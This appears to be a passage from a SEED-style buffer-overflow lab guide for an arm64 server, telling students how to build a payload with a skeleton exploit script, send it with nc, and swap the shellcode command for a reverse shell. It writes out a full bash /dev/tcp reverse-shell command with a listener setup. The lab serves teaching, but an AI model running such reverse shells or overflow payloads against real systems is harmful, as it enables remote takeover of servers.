The Level 1 server, `server-1`, is at `10.9.0.5`, port 9090. For this level, it prints the frame pointers and the buffer's address as hints.

1. Send the server a harmless message first, and press Ctrl-C to end `nc`:

   ```
   $ echo hello | nc 10.9.0.5 9090
   ^C
   ```

2. Read its log, `/var/log/seed/bof-server-1.log`. It shows something like this (your numbers will differ):

   ```
   Got a connection from 10.9.0.1
   Starting stack
   Input size: 6
   Frame pointer (x29) inside foo():  0x0000fffffffff110
   Frame pointer (x29) inside bof():  0x0000fffffffff080
   Buffer's address inside bof():     0x0000fffffffff0a0
   ==== Returned Properly ====
   ```

The buffer's address is above `bof()`'s frame pointer. The return address is stored at the frame pointer plus 8, so the buffer lies above `bof()`'s return address. That differs from x86 and amd64, where the buffer lies below it, and it raises a question you must answer: how can an overflow change a return address?

The server accepts up to 517 bytes, which overflows the buffer. Your job is to build a payload that exploits this, save it in a file, and send it:

```
$ cat badfile | nc 10.9.0.5 9090
```

If `stack` returns normally, the log says `==== Returned Properly ====`. If it does not, `stack` probably crashed. The server keeps accepting connections either way.

### Running your commands

`~/lab/attack-code/exploit.py` is a skeleton that writes your payload to `badfile`. The server copies your input with `memcpy()`, which does not stop at a zero byte, so your payload may contain zeros. It will: the two highest bytes of each address are zero.

1. In `exploit.py`, replace the values marked `Need to change`.
2. Write the payload, and send it to the server:

   ```
   $ cd ~/lab/attack-code
   $ ./exploit.py                    # writes badfile
   $ cat badfile | nc 10.9.0.5 9090
   ```

3. If your exploit works, the server runs the command in your shellcode, and its output appears in the server's log. Show that you can make the server run your commands.

### Reverse shells

Running a fixed command is not what an attacker wants. They want a root shell on the server, to type any command. A reverse shell is a shell on a remote machine that connects back to the attacker. Its input, output and errors go through a network connection. At the attacker's end, `nc` listens for that connection.

This command starts a reverse shell:

```
/bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1
```

- `/bin/bash -i`: an interactive shell, with a prompt
- `> /dev/tcp/10.9.0.1/9090`: its output (file descriptor 1) goes to a TCP connection to port 9090 of `10.9.0.1`, your machine
- `0<&1`: its input (file descriptor 0) comes from the same connection
- `2>&1`: so do its errors (file descriptor 2)

1. Start `nc` in your second terminal:

   ```
   $ nc -nv -l 9090
   Listening on 0.0.0.0 9090
   ```

2. Change the command string in your shellcode to the reverse shell command, and send your payload again.
3. When the shell starts, `nc` prints `Connection received on 10.9.0.5 ...`, and what you type runs on the server.

> **Questions:** The buffer lies above `bof()`'s return address. How, then, did your overflow change a return address? Compare your answer with [How an overflow takes control](#concepts-how-an-overflow-takes-control).

> **Check:** the Check passes when server 1's log shows output from your shellcode's command (SEED's `(^_^) SUCCESS SUCCESS (^_^)`, `Hello 64`, or the output of `id`), or while a program your payload started on server 1, such as a reverse shell, is still running. If you use a reverse shell, keep it open while you press Check.
